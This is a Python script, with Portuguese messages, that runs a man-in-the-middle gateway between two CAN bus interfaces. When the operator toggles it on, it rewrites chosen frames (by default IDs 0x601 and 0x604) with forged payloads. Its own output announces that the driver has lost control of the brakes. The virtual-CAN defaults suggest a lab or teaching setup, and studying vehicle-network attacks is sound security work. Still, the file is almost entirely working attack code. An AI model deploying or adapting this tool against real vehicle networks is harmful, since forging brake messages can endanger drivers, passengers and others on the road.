import argparse
import time
import threading
import can
import sys

CAN_INTERFACE = "socketcan"

class MitmGateway:
    def __init__(self, in_bus, out_bus, mitm_targets=None, mitm_payloads=None):
        self.in_bus = in_bus
        self.out = out_bus
        
        self.mitm_targets = set(mitm_targets) if mitm_targets else set()
        self.mitm_payloads = mitm_payloads if mitm_payloads else {}
        
        self._last_print_times = {}
        self.attack_active = False 
        self.running = True

        self.stats = {"forwarded": 0, "mitm_modified": 0}

    def _process_and_send(self, msg):
        now = time.monotonic()
        arb_id = msg.arbitration_id

        if self.attack_active and arb_id in self.mitm_targets:
            fake_data = self.mitm_payloads.get(arb_id)
            if fake_data is not None:
                msg.data = bytearray(fake_data)
                self.stats["mitm_modified"] += 1
                
                last_time = self._last_print_times.get(arb_id, 0)
                if now - last_time > 1.0:
                    print(f"\n[MitM] Freio intercetado! ID 0x{arb_id:03X} modificado para {msg.data.hex().upper()}")
                    self._last_print_times[arb_id] = now

        self.out.send(msg)
        self.stats["forwarded"] += 1

    def can_worker(self):
        while self.running:
            try:
                msg = self.in_bus.recv(timeout=0.1)
                if msg:
                    self._process_and_send(msg)
            except Exception:
                pass

    def keyboard_worker(self):
        while self.running:
            try:
                input() 
                self.attack_active = not self.attack_active
                if self.attack_active:
                    print("\n>>> [MODO ATIVO] O condutor perdeu o controle do freio! <<<")
                else:
                    print("\n>>> [MODO PASSIVO] O condutor recuperou o controlo. <<<")
            except (EOFError, KeyboardInterrupt):
                self.running = False
                break

    def run(self):
        t_can = threading.Thread(target=self.can_worker, daemon=True)
        t_kb = threading.Thread(target=self.keyboard_worker, daemon=True)
        
        t_can.start()
        t_kb.start()

        print("\n>>> MODO PASSIVO: O carro está a funcionar normalmente.")
        print(">>> Pressione ENTER para ATIVAR/DESATIVAR o ataque MitM.")

        try:
            while self.running and t_can.is_alive():
                time.sleep(0.5)
        except KeyboardInterrupt:
            print("\n\nEncerrando MitM...")
            print(f"Estatísticas finais: {self.stats}")
            self.running = False


def main():
    parser = argparse.ArgumentParser(description="Man-in-the-Middle")
    parser.add_argument("--in", dest="in_bus", default="vcan0")
    parser.add_argument("--out", dest="out_bus", default="vcan2")
    parser.add_argument("--mitm-targets", default="0x601,0x604")
    parser.add_argument("--mitm-payload", default="00,00,00,00;00")

    args = parser.parse_args()

    mitm_targets = []
    mitm_payloads = {}
    
    if args.mitm_targets and args.mitm_payload:
        targets = [int(x.strip(), 16) for x in args.mitm_targets.split(",")]
        payload_strs = args.mitm_payload.split(";")
        
        for i, t in enumerate(targets):
            if i < len(payload_strs):
                payload_bytes = bytes.fromhex(payload_strs[i].replace(",", ""))
                mitm_targets.append(t)
                mitm_payloads[t] = payload_bytes
                print(f"  MitM Alvo: 0x{t:03X} -> Payload: {payload_bytes.hex().upper()}")

    in_bus = can.interface.Bus(channel=args.in_bus, interface=CAN_INTERFACE)
    out_bus = can.interface.Bus(channel=args.out_bus, interface=CAN_INTERFACE)

    gateway = MitmGateway(in_bus, out_bus, mitm_targets, mitm_payloads)

    print(f"MitM ligado: {args.in_bus} -> {args.out_bus}")
    
    try:
        gateway.run()
    except KeyboardInterrupt:
        pass
    finally:
        in_bus.shutdown()
        out_bus.shutdown()

if __name__ == "__main__":
    main()
